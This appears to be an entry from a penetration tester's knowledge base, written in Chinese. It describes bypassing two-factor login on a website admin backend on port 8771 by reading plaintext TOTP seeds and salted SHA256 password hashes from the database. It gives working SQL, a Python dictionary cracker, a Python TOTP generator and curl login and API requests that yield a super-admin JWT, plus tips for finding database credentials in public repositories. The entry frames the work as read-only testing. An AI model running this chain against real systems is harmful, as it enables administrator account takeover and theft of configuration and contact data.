# 数据库明文 google_secret + 加盐 SHA256 口令 → 官网管理后台 2FA 联合绕过与 JWT 接管

## 结论

管理员表 `admin_user_info` 同时存 `pass_word`（加盐 SHA256）与**明文 `google_secret`（TOTP 种子）**。
拿到库读权限后：离线还原第一因子 + 现算第二因子 → 登录 `/web-site-admin/api/login/v1/login`
→ 得超级管理员 JWT，可读管理员列表、项目配置、联系方式、下载链接、IP 白名单等。

> 通用 DB→2FA 链与写权限证明见 kb#39557（8891 支付总后台实例）。
> 本条是 **8771 官网管理后台**的独立实例，补充了口令算法与后台只读接口面。
> 登录响应码 oracle（4001/4002/4009）见 kb#39524；同后台 OpenAPI 泄露见 kb#39493。

## 前置

| 项 | 要求 |
|---|---|
| 凭据 | MySQL 超级账号可读管理库（来源优先：公开 Gitea/GitHub 仓的 application-dev.yml 等） |
| 网络 | 执行机能直连 3306；目标管理后台独立端口可达（本文实测 8771） |
| 会话 | 同运营方另一套后台的已知弱口令账号，用于**校准口令算法** |
| 边界 | 只读验证：读表 + 只读接口；不改业务表、不写配置 |

## 口令算法（实测）

```
pass_word = base64( sha256( pass_word_salt 字符串 + 明文口令 ) )
```

校准方法：拿同库一个已知明文口令的账号（如 `admin / 123456`）复算，与 `pass_word` 逐位相等
后再批量比对字典。常见变体：`salt+pwd` vs `pwd+salt`、是否 hex 再 base64、是否附加 pepper——
先试标准写法，命中即停。

## 步骤

### 1) 读管理员记录

```sql
SELECT login_account, pass_word, pass_word_salt, google_secret
FROM <schema>.admin_user_info
WHERE login_account='<user>';
```

- `pass_word`：44B base64（sha256 摘要 base64）
- `google_secret`：32 位 base32 明文 ⇒ 2FA 已可复算

### 2) 离线还原口令

```python
import base64, hashlib
target = "<pass_word>"
salt   = "<pass_word_salt>"
for pwd in ["123456","admin","admin123","888888","111111","Admin@123456"]:
    if base64.b64encode(hashlib.sha256((salt + pwd).encode()).digest()).decode() == target:
        print("HIT:", pwd); break
```

### 3) 生成 TOTP

```python
import base64, hmac, hashlib, struct, time
s = "<google_secret>"
key = base64.b32decode(s + "=" * (-len(s) % 8))
c = int(time.time()) // 30
d = hmac.new(key, struct.pack(">Q", c), hashlib.sha1).digest()
o = d[19] & 0x0f
print("%06d" % ((struct.unpack(">I", d[o:o+4])[0] & 0x7fffffff) % 1000000))
```

### 4) 登录

```bash
curl -sS --noproxy '*' -H 'Content-Type: application/json' \
  -d '{"loginAccount":"<user>","passWord":"<PWD>","verificationCode":"<TOTP>"}' \
  http://<IP>:8771/web-site-admin/api/login/v1/login
```

判据：

```json
{"code":200,"msg":"成功！","data":{"loginAccount":"<user>","roleName":"超级管理员",
 "authorization":"Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9..."}}
```

### 5) 会话可用性（只读）

```bash
curl -sS --noproxy '*' -H 'Content-Type: application/json' \
  -H 'Authorization: Bearer <JWT>' \
  -d '{"pageNum":1,"pageSize":3,"userId":"<后台userId>"}' \
  http://<IP>:8771/web-site-admin/api/user/v1/list
```

判据：`code:200` + `data.records`。同法只读 `/api/project/v1/list`、`/api/project-contact/v1/list`、
`/api/download-link/v1/list`、`/api/whiteList/v1/list`，均 `code:200` 即证明超级管理员面真实可用。
（`userId` 从登录响应/用户列表/前端 token 解析取得，注意别被污染文本误导。）

## 常见失败原因

| 现象 | 根因 | 对策 |
|---|---|---|
| `4001` 用户不存在 | 登录名与库里 `login_account` 不一致 | 以库中原值为准 |
| `4002` 口令错 | 哈希拼接顺序/编码不对，或口令不在字典 | 先用已知账号校准算法；换拼接顺序 |
| `4009` 验证码错 | 取错管理员行 / 时钟偏差 / 绑定的不是本后台 | 确认 `is_delete=0`、`state` 正常；`date -u` 校准；同运营方可能多套后台各自绑定 |
| 401 用旧 token | JWT 过期或缺必带头 | 重登取新 `authorization`，按 OpenAPI 补齐 |

## 收尾

- 口令、`google_secret`、JWT 一律脱敏后入报告（只写「存在/算法/位数」）。
- 只做只读接口验证；配置写入、管理员增删改需单独授权。